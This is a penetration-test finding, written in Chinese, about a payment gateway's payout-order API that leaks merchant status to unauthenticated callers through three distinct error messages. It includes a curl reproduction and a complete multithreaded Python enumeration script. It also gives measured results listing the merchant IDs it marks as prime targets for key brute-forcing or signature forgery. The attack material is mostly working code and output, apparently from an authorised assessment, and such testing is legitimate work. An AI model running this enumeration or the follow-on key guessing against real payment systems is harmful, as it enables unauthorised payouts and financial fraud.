# 支付网关代付下单接口：未认证商户枚举三态 oracle

## 前置条件
- `POST /api/order/api/v1/payout/orders/add` 公网可达（本靶前置 nginx，JSON 请求体）。
- 无需任何 Cookie / Authorization / 商户密钥 / 有效签名。签名随便填（如 `deadbeef`）。
- 执行机若配了系统代理，必须 `curl --noproxy '*'`；urllib 场景确认没有走 proxy。

## 三态判据（HTTP 200，body 统一 `{"code":500,"msg":"...","data":null}`）

| msg 文案 | 含义 | 对后续利用的价值 |
|---|---|---|
| `商户不存在或未启用` | 商户 ID 不存在，或存在但被停用 | ID 空间探测 / 确认有效段 |
| `IP地址不在白名单中` | 商户存在且已启用，但配置了来源 IP 白名单 | 存在但需从商户侧 IP 发起，暂不可用 |
| `签名验证失败` | 商户存在、已启用、**未配置 IP 白名单**，请求已放行到验签阶段 | 撞密钥 / 伪造签名的首选目标 |

> 文案顺序说明校验链是串行且前置于验签：先查商户 → 再查 IP 白名单 → 最后验签。
> 文案必须是三种不同文案才有区分力；如果只回一种通用错误，oracle 不成立。

## 单发复现（merchantId 是唯一变量）

```bash
curl -sS --noproxy '*' -X POST 'https://<TARGET_HOST>/api/order/api/v1/payout/orders/add' \
  -H 'Content-Type: application/json' \
  -H 'User-Agent: Mozilla/5.0' \
  -d '{"merchantId":"35","merOrderNum":"I0001","price":0.01,"accountName":"A","accountNum":"1","accountBank":"B","remark":"R","timestamp":"1794412000","notifyUrl":"https://example.com/cb","sign":"deadbeef"}'
```

控制组建议至少三发：
- 一个明确不存在的 ID（如 `2`）→ NOSUCH
- 一个从别处已知存在的 ID → SIGN / WHITELIST
- 同一个已知存在 ID 连发两次 → 文案一致（排除偶发 500）

## 批量枚举脚本（sweep.py）

```python
import json, time, os, sys, ssl, urllib.request, urllib.error
import concurrent.futures

UA = os.environ.get("ARTEX_UA", "Mozilla/5.0")
U = "https://<TARGET_HOST>/api/order/api/v1/payout/orders/add"
CTX = ssl.create_default_context()

def post(mid, sign="deadbeef", tag="S", retries=3):
    body = {
        "merchantId": str(mid),
        "merOrderNum": f"X{tag}{mid}{int(time.time()*1000)%1000000}",
        "price": 0.01,
        "accountName": "A",
        "accountNum": "1",
        "accountBank": "B",
        "remark": "R",
        "timestamp": str(int(time.time())),
        "notifyUrl": "https://example.com/cb",
        "sign": sign,
    }
    data = json.dumps(body).encode()
    last = ""
    for i in range(retries):
        req = urllib.request.Request(U, data=data, headers={
            "Content-Type": "application/json", "User-Agent": UA})
        try:
            r = urllib.request.urlopen(req, timeout=30, context=CTX)
            return r.read().decode()[:300]
        except urllib.error.HTTPError as e:
            return e.read().decode()[:300]
        except Exception as e:
            last = f"ERR {type(e).__name__}:{e}"
            time.sleep(1.0 + i * 1.5)
    return last

def cls(txt):
    if "签名验证失败" in txt: return "SIGN"
    if "白名单" in txt:       return "WHITELIST"
    if "商户不存在" in txt:   return "NOSUCH"
    if txt.startswith("ERR"): return "ERR"
    return "OTHER"

def work(mid):
    time.sleep((mid % 5) * 0.12)   # 抖动，避免同步打爆
    return mid, post(mid)

if __name__ == "__main__":
    mode = sys.argv[1] if len(sys.argv) > 1 else "ctl"
    if mode == "ctl":
        for mid in [1, 2, 35, 40]:
            print("CTL", mid, post(mid, tag="C"))
        sys.exit(0)
    start, end = int(sys.argv[2]), int(sys.argv[3])
    outf = sys.argv[4] if len(sys.argv) > 4 else "sweep.jsonl"
    ids = list(range(start, end + 1))
    t0 = time.time()
    with open(outf, "w") as f, concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
        for mid, resp in ex.map(work, ids):
            c = cls(resp)
            f.write(json.dumps({"mid": mid, "class": c, "resp": resp}, ensure_ascii=False) + "\n")
            f.flush()
            if c not in ("NOSUCH",):
                print(f"HIT {mid} {c} {resp}", flush=True)
    print("DONE wall", round(time.time() - t0, 1), flush=True)
```

用法：

```bash
python3 sweep.py ctl                # 控制组
python3 sweep.py range 1 300 out.jsonl
```

## 本靶实测结论（2026-11-12，task#87 / finding 795）

- 扫描 `merchantId=41..300`，260 次请求 0 网络错误（5 并发）。
- 分类：**227 NOSUCH / 23 WHITELIST / 10 SIGN**。
- `76..300` 全部 NOSUCH → 该环境商户 ID 空间实际止于 75（41..75 全部存在且启用）。
- `SIGN`（存在 + 无 IP 白名单，可直接撞密钥/伪造签名）：`49, 50, 56, 57, 58, 59, 60, 63, 69, 72`。
- `WHITELIST`（存在 + 有 IP 白名单）：`41-48, 51-55, 61, 62, 65, 66, 67, 68, 71, 73, 74, 75`。
- 另：`merchantId=1` 返回 SIGN（已知存在的对照商户）。

## 注意 / 边界
- 本接口是**写接口**（代付下单）。用无效 sign + 0.01 金额做探测时，只有 SIGN 类商户才会真正进入验签与后续逻辑；批量阶段建议只用极小金额与无效签名，不要构造可用签名。
- WHITELIST 类商户即使 key 正确，从非白名单出口仍会被拒——枚举结果可用来提前排雷，避免在不可能成功的商户上浪费撞库。
- 若目标对同一出口有频控，扩到 429/503 时降并发并退避，不要把限速误判成"商户不存在"。
